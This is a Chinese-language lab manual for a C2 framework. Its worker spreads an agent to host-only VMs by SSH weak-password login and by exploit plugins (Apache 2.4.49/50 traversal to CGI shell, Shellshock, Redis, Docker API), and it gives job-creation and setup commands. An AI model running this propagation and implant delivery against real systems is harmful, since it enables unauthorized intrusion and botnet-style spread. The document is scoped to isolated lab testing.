# Atomic-Lab 真实 VM 实验室手册

> 仅用于本地隔离 Host-only / 内网专用虚拟化网络中的自建靶机。不要连接公网或未授权资产。所有利用插件均标记 `LabOnly` 或仅用于实验。

## 1. 推荐拓扑

```text
Host-only / 隔离虚拟网络: 192.168.56.0/24（示例；可按实际环境调整）

 192.168.56.10   c2         Windows/Linux，运行 c2.exe（Agent TLS :1995 / API :8443 / Admin SSH :2222 / Worker RPC :7443）
 192.168.56.20   worker     Linux，运行 propagator-worker.exe（SSH/Telnet/exploit job 执行）
 192.168.56.21   target-ssh Ubuntu/Debian 快照，sshd + 实验室弱口令账户
 192.168.56.22   target-web Ubuntu/Debian 快照，故意配置的 Apache 2.4.49/2.4.50 或 mock HTTP 服务
 192.168.56.23   target-redis / docker / shellshock mock（按需启动，一次只开一个）
```

强制要求：
- 所有 VM 使用 **Host-only / Internal Network**，不要桥接到真实办公网/公网。
- 每个靶机保留 **干净快照**（`clean`），每次破坏性/利用实验后恢复快照。
- 宿主机防火墙禁止 VM 网段访问公网（如需要安装软件请在 clean 快照阶段离线安装后保存快照）。
- 凭据只使用实验室专用口令，不使用真实账号/密钥。

## 2. 准备 C2 主机（192.168.56.10）

```powershell
Set-Location Y:\新建文件夹\atomic-lab
Set-ExecutionPolicy -Scope Process Bypass
. .\scripts\goenv.ps1
Copy-Item configs\c2.example.toml configs\c2.toml
```

编辑 `configs\c2.toml`：
- `database.path = "data/c2.sqlite3"`
- `agent.listen = "0.0.0.0:1995"`（仅隔离网卡；不要暴露到公网）
- `api.listen = "0.0.0.0:8443"`（或仅 worker 可达网卡）
- `admin_ssh.listen = "127.0.0.1:2222"`（建议仅本机管理）
- `propagator_rpc.listen = "0.0.0.0:7443"`（worker 可达）
- `artifacts.dir = "artifacts"`、`public_key_file = "secrets/artifact-signing.pub"`
- `lab.allowed_cidrs = ["192.168.56.0/24"]`、`protected_ips = ["192.168.56.10"]`

生成证书/密钥/管理员：

```powershell
.\bin\c2-tool.exe certgen -cert certs\c2-server.crt -key certs\c2-server.key -hosts "192.168.56.10,127.0.0.1,localhost"
.\bin\c2-tool.exe rpccerts -dir certs -hosts "192.168.56.10,127.0.0.1,localhost" -client-cn worker-1
.\bin\c2-tool.exe artifact-keygen -dir secrets
.\bin\c2-tool.exe bootstrap-admin -db data\c2.sqlite3 -username admin
# 记下一次性显示的管理员口令
.\bin\c2-tool.exe create-token -db data\c2.sqlite3 -name lab-admin -scopes admin -ttl-hours 24
# 记下一次性显示的 API token（写入 $env:ATOMIC_API_TOKEN）
.\bin\c2-tool.exe create-enrollment -db data\c2.sqlite3 -name lab -max-uses 10 -ttl-hours 72
# 记下 enrollment token（配置给 Agent）
.\bin\c2-tool.exe sshkey -out configs\admin_ed25519_key -comment admin
```

将 `configs\admin_ed25519_key.pub` 内容合并到 `admin_ssh.authorized_keys_file` 指定文件（注释必须为 C2 用户名，例如 `admin`）。
启动 C2：

```powershell
.\bin\c2.exe -config configs\c2.toml
```

健康检查（隔离网卡）：

```powershell
Invoke-RestMethod -Uri https://192.168.56.10:8443/api/v1/healthz -SkipCertificateCheck
# metrics 需 Bearer
Invoke-RestMethod -Uri https://192.168.56.10:8443/api/v1/metrics -Headers @{Authorization="Bearer $env:ATOMIC_API_TOKEN"} -SkipCertificateCheck
```

## 3. 准备 Worker（192.168.56.20）

将以下文件复制到 worker 主机（离线/共享介质）：
- `bin\propagator-worker.exe`
- `certs\worker.crt`、`certs\worker.key`、`certs\internal-ca.crt`
- `certs\c2-server.crt`（API 自签证书作为 trusted CA；或替换为正式 CA 证书）
- `secrets\artifact-signing.pub`
- 本地凭据 profile：在 C2 主机生成后复制（不要复制明文口令）
  ```powershell
  .\bin\c2-tool.exe profile-create -out configs\lab-profile.json -profile lab `
    -vault-key secrets\vault.key -cred "labuser:LAB_PASSWORD"
  ```
  将 `configs\lab-profile.json` 与 `secrets\vault.key` 以权限受控方式复制到 worker。

Worker 启动示例（Linux 二进制运行于 Linux Worker；Windows 上可用同参数做 loopback 验证）：

```bash
./propagator-worker \
  -rpc-url https://192.168.56.10:7443 \
  -rpc-cert certs/worker.crt -rpc-key certs/worker.key -rpc-ca certs/internal-ca.crt \
  -worker-id worker-1 \
  -allowed-cidrs 192.168.56.0/24 -protected-ips 192.168.56.10 \
  -profile configs/lab-profile.json -vault-key secrets/vault.key \
  -api-url https://192.168.56.10:8443 -api-ca certs/c2-server.crt \
  -api-token "$ATOMIC_API_TOKEN" \
  -artifact-pub secrets/artifact-signing.pub \
  -artifact ./bin/agent
```

说明：
- `worker-id` 必须等于 worker 客户端证书 CN（默认 `worker-1`）
- `-allowed-cidrs` 必填（fail-closed）；`-protected-ips` 防止误打 C2
- `-artifact ./bin/agent` 提供本地 artifact 覆盖；也可只给 `-artifact-id` 由 worker 通过 C2 API 一次性 token 下载并校验 SHA-256 + Ed25519
- `-profile` 使用 AES-256-GCM 加密的凭据文件；`vault.key` 必须与生成 profile 时一致

## 4. 场景一：凭据传播 + Agent 上线闭环

1. 启动 `target-ssh`（192.168.56.21），准备实验室弱口令账户（仅 lab）。
2. 创建 credential job：
   ```powershell
   .\bin\c2-tool.exe create-job -db data\c2.sqlite3 -name cred-lab `
     -mode credential -cidrs 192.168.56.21/32 -ports 22 -protocol ssh -concurrency 2
   ```
   （若使用 profile 内用户名/口令，worker 端通过 `-profile` 加载；job 的 credential_profile 仅用于标注。）
3. Worker 租约并执行：SSH 连接 → `TryCredentials` → 上传 `agent` artifact → 远程 `sha256sum` 校验 → `nohup` 启动。
4. 目标 Agent 使用 enrollment token 连接 `192.168.56.10:1995` 注册。
5. C2 网关收到注册后：
   - `agents` 表新增/更新记录为 `online`
   - `MarkAssetsOnlineByIP(sourceIP, agentID)` 把同源 IP 的 `delivered` 资产置为 `online`
6. 验证：
   ```powershell
   # 管理 SSH（若已配置密钥） exec 或 shell 输入：
   status
   agents
   tasks
   ```
   或 API：
   ```powershell
   Invoke-RestMethod -Uri https://192.168.56.10:8443/api/v1/assets -Headers @{Authorization="Bearer $env:ATOMIC_API_TOKEN"} -SkipCertificateCheck
   ```
   预期 asset 状态 `delivered` → `online`，`agent_id` 非空。

## 5. 场景二：Exploit Job（Apache / Shellshock / Redis / Docker）

示例（Apache 2.4.49 mock 或真实 lab httpd）：

```powershell
.\bin\c2-tool.exe create-job -db data\c2.sqlite3 -name apache-demo `
  -mode exploit -cidrs 192.168.56.22/32 -ports 80 -protocol http `
  -plugin-ids V-05-apache-2449-42013 -check-only=false `
  -targets 192.168.56.22:80 -concurrency 1
```

Worker 执行流程：
- `Fingerprint` → Apache Server 头 2.4.49/2.4.50
- `Check`（只读 traversal `/etc/hostname`）→ vulnerable
- `Exploit`（lab CGI `/bin/sh`）→ `ApacheExecutor`（Kind `apache-cgi-http`）
- 若 job 带 `-artifact-id` 且 Worker 配置下载/验签：`Deliver` 上传 agent、远程校验、启动
- 上报 `assets`（exploited/delivered）、`exploit_findings`（plugin_id/CVE/check_status/exploit_status/evidence）、`stats`，`final=true` 将 job 置 `completed`
- C2 API 查询：
  ```powershell
  Invoke-RestMethod -Uri https://192.168.56.10:8443/api/v1/propagation/jobs -Headers @{Authorization="Bearer $env:ATOMIC_API_TOKEN"} -SkipCertificateCheck
  Invoke-RestMethod -Uri https://192.168.56.10:8443/api/v1/findings -Headers @{Authorization="Bearer $env:ATOMIC_API_TOKEN"} -SkipCertificateCheck
  ```

其他插件（按实验快照选择）：
- Shellshock：`V-01-shellshock`，mock CGI 或 lab Apache CGI
- Redis：`V-20-redis-unauthorized`，仅 SET/GET/DEL 安全写验证，Exploit 返回 `exploited` 但不自动投递（非 shell Executor）
- Docker API：`V-21-docker-api-unauthorized`，仅在隔离 lab Docker API 2375 上创建特权 host-network 容器，Close 强制删除
- Log4Shell：`V-10-log4shell`，回调 Check；Exploit 诚实返回 `lab_harness_required`（未捆绑 LDAP/class-loading harness）
- Ghostcat：`V-12-ghostcat`，AJP13 只读读取 `/WEB-INF/web.xml`；Exploit 诚实返回 `vulnerable_file_read`
- Apache：`V-05-apache-2449-42013`

## 6. 场景三：安全更新 staging（可选）

Agent `update` 任务不会热替换运行中的二进制，只做下载 + SHA-256 + Ed25519 验签 + staging：

- 配置 Agent（可通过 `cmd/agent` 对应环境/配置项或 `agent.Config`）：`UpdatePublicKeyHex`、`UpdateStagingDir`
- 通过 API 创建任务：
  ```json
  {"type":"update","payload":{"url":"http://192.168.56.10/lab/agent-new","sha256":"<64 hex>","signature":"<ed25519 hex>","filename":"agent-new.bin"}}
  ```
- 成功返回 `staged_path`，由实验者确认后自行替换/回滚；默认不会执行未签名文件。

## 7. 真实 VM 验收清单

- [ ] Host-only 网络，VM 无法访问公网/真实办公网
- [ ] 所有靶机有 `clean` 快照；实验后已恢复
- [ ] C2 启动日志显示 gateway/API/admin SSH（以及配置后的 mTLS RPC / artifact store）监听
- [ ] `/api/v1/healthz` 200；`/api/v1/metrics` 可读取
- [ ] `c2-tool create-job` → worker `lease` 成功（worker 日志 `leased job`）
- [ ] credential job：SSH/Telnet 登录成功 → artifact 上传/校验/启动 → Agent 注册 → asset `delivered→online`
- [ ] exploit job：至少 1 个插件 `vulnerable/exploited` finding 写入 `exploit_findings`，job 状态 `completed`
- [ ] `c2-tool list-jobs` / API `/propagation/jobs` 可复查状态与 stats
- [ ] 日志无明文口令/私钥/token 泄漏（token 仅创建时一次性显示）
- [ ] 停止 C2/Worker 后进程干净退出，无残留容器/临时文件（Docker Executor Close 已清理；目标临时 artifact 按插件行为）

## 8. 故障排查

| 现象 | 检查 |
|---|---|
| Worker lease 403 | 客户端证书 CN 是否等于 `-worker-id`；`-rpc-cert/key` 是否匹配 `rpccerts` 生成的文件 |
| Worker TLS 握手失败 | `-rpc-ca` 是否为生成 server cert 的 internal CA；server cert SAN 是否包含 `-rpc-url` 中的 IP/主机名 |
| 无 job 可租 | `c2-tool list-jobs -db data\c2.sqlite3` 是否为 `pending`/过期 running；RPC 与 C2 是否使用同一 SQLite 文件 |
| Agent 无法注册 | enrollment token 是否过期/用完、Agent pin 是否为 `c2-tool certgen` 对应 SPKI pin、Agent 到 :1995 网络可达 |
| Asset 不转 online | Agent source IP 是否与 asset address 匹配（NAT/代理会导致不匹配，见限制）；agent 是否成功注册 |
| artifact 下载 401 | `ATOMIC_API_TOKEN` 是否有效/有 write scope；token 是否过期/被重用；Worker 与 C2 时钟是否大致同步 |
| artifact 验签失败 | `-artifact-pub` 是否对应 `artifact-add` 使用私钥的同一 key pair；artifact 是否被替换 |
| exploit job 全 not_vulnerable | 目标版本/协议/mock 是否符合插件 AffectedHint；worker scope 是否允许目标 |
| `go test -race` 无法运行 | 本机需 gcc/CGO；可在带 gcc 的 Kali/Linux 构建机执行（代码未依赖 CGO 运行时特性） |

## 9. 已知限制（交付说明）

- 本项目为隔离实验室版本：部分插件（Log4Shell/Ghostcat）只做到诚实检测，不捆绑完整 RCE harness/不伪造成功。
- 在线确认按源 IP 匹配，不适用于 NAT/多目标共源 IP；生产化需 asset token/job token 绑定。
- Agent `update` 只做签名验证 + staging，不自动替换/执行运行中的二进制；需运维确认后 rollout。
- 本环境无 gcc，未实际执行 `go test -race`；已通过普通 `go test ./...`、`go vet ./...`、`go build ./...`。
- 真实 VM 演练需按本手册在隔离虚拟化环境中执行；自动化测试均使用 loopback/httptest/raw TCP mock。
